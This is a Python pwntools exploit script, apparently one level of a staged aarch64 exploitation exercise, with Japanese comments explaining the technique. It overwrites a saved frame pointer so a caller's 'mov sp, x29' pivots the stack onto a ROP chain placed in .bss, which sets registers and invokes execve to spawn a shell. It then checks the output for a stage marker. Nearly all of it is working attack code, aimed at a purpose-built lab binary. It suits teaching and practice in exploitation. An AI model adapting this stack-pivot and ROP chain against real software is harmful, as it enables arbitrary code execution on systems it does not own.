"""壊した x29 を outer の mov sp, x29 に食わせるピボット（Lv16）。"""

from .common import *

from . import marker as stage_marker

__NR_EXECVE = 221


def main() -> bool:
    """フレームポインタ経由のスタックピボット。

    vuln() は 72 バイトしか読まないので、保存 x30 には届かない（戻り先は書けない）。
    代わりに middle() の保存 x29 を壊す。middle の epilogue は普通の ldp なので、
    偽の x29 がレジスタに載ったまま outer() に戻り、outer の `mov sp, x29` で sp が
    2段目のチェーン（.bss の stage）に移る。x86 の leave; ret に近いが、
    aarch64 は ldp で x29/x30 を同時に復元するぶん、壊す場所が1つ手前になる。
    """
    elf = ELF(binary("hello_aarch64_pivot"), checksec=False)
    stage = elf.symbols["stage"]

    chain = bytearray(512)
    chain[8:16] = p64(elf.symbols["gadget_set_x0"])     # outer の ldp が読む x30
    chain[16:24] = p64(elf.symbols["binsh"])            # outer が x29+16 を puts する
    chain[32:40] = p64(elf.symbols["binsh"])            # x0（sp は +32 から始まる）
    chain[40:48] = p64(elf.symbols["gadget_set_x1"])
    chain[48:56] = p64(elf.symbols["argv_lv16"])
    chain[56:64] = p64(elf.symbols["gadget_set_x2"])
    chain[64:72] = p64(0)
    chain[72:80] = p64(elf.symbols["gadget_set_x8"])
    chain[80:88] = p64(__NR_EXECVE)
    chain[88:96] = p64(elf.symbols["gadget_syscall"])

    io = process(binary("hello_aarch64_pivot"))
    try:
        io.send(bytes(chain))                 # 1) .bss に2段目を置く
        io.send(b"A" * 64 + p64(stage))       # 2) middle の保存 x29 を stage に
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
    finally:
        io.close()
    print(out[-OUT_TAIL:])
    return stage_marker(16) in out


def run() -> bool:
    return main()
